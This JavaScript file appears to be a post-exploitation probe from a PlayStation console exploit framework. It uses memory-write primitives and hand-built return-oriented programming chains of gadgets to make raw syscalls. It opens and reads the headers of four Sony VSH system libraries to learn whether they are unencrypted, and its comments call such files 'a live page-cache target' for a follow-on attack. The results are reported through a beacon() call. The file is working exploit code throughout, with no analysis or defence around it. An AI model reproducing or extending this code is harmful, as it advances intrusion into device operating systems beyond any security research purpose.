// probe206 — are the VSH managed DLLs plaintext .NET assemblies (MZ/BSJB) or
// SELF-wrapped?  A plaintext IL file is a live page-cache target.
//
//   round 0: randomized_path(0, pbuf, &len)
//   round 1: probe <app>/common_ex/lib/{Sce.Vsh.Registry.dll.sprx,
//            Sce.Vsh.dll.sprx, Sce.PlayStation.Core.dll.sprx,
//            Sce.Vsh.AppDbWrapper.dll.sprx}
//            each: open -> read(0x40) -> lseek(END) -> close
const p206_SYS_OPEN = 5;
const p206_SYS_CLOSE = 6;
const p206_SYS_READ = 3;
const p206_SYS_LSEEK = 0x1de;
const p206_SYS_RANDOMIZED_PATH = 0x25a;
const p206_O_RDONLY = 0;

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

const p206_FILES = [
  '/common_ex/lib/Sce.Vsh.Registry.dll.sprx',
  '/common_ex/lib/Sce.Vsh.dll.sprx',
  '/common_ex/lib/Sce.PlayStation.Core.dll.sprx',
  '/common_ex/lib/Sce.Vsh.AppDbWrapper.dll.sprx',
];

let p206_pbuf = 0;
let p206_lenptr = 0;
let p206_hdr = [];
let p206_size = [];
let p206_ret = [];

function p206_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p206_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p206_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p206_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p206_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return words;
}

function p206_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p206_fd_call(T, fd_slot, rax, rest) {
  const raw = [T.pop_rdi, fd_slot, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p206_pbuf = malloc(0x100);
  p206_lenptr = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p206_pbuf + i, 0);
  write64(p206_lenptr, 0x100);
  for (let i = 0; i < p206_FILES.length; i++) {
    p206_hdr.push(malloc(0x40));
    p206_size.push(malloc(8));
    p206_ret.push(malloc(8));
    for (let j = 0; j < 0x40; j++) write8(p206_hdr[i] + j, 0);
    write64(p206_size[i], 0);
    write64(p206_ret[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
  for (let i = 0; i < p206_FILES.length; i++) globalThis.PROBE_OUTPUTS.push({ addr: p206_hdr[i], length: 8, tag: 'h' + i });
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p206_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p206_pbuf, p206_lenptr], tag: 'randomized_path' },
    ];
  }

  const len = p206_u32(p206_lenptr);
  const nul = len > 0 ? len - 1 : 10;
  const plan = [];
  for (let i = 0; i < p206_FILES.length; i++) {
    const fd_slot = p206_size[i]; // reuse the size slot to hold the fd temporarily
    plan.push({ raw: p206_write_string_raw(T, p206_pbuf + nul, p206_FILES[i]), tag: 'p' + i });
    const open_raw = p206_call(T, p206_SYS_OPEN, [p206_pbuf, p206_O_RDONLY]);
    open_raw.push(T.pop_rdi, fd_slot, T.store_rax);
    plan.push({ raw: open_raw, tag: 'o' + i });
    plan.push({ raw: p206_fd_call(T, fd_slot, p206_SYS_READ, [T.pop_rsi, p206_hdr[i], T.pop_rdx, 0x40]), tag: 'r' + i });
    plan.push({ raw: [T.pop_rdi, p206_ret[i], T.store_rax], tag: 's' + i });
    plan.push({ raw: p206_fd_call(T, fd_slot, p206_SYS_CLOSE, []), tag: 'c' + i });
  }
  return plan;
}

function p206_magic(i) {
  let s = '';
  for (let j = 0; j < 8; j++) s += ('00' + stage_view.getUint8(p206_hdr[i] - native_context.stage.backing + j).toString(16)).slice(-2);
  return s;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 2;
}

function poc_finish() {
  let text = `len=${p206_u32(p206_lenptr)}`;
  for (let i = 0; i < p206_FILES.length; i++) {
    text += `|f${i}=${p206_FILES[i].split('/').pop()}:m=${p206_magic(i)},r=0x${p206_u64(p206_ret[i]).toString(16)}`;
  }
  beacon('P206', text);
}
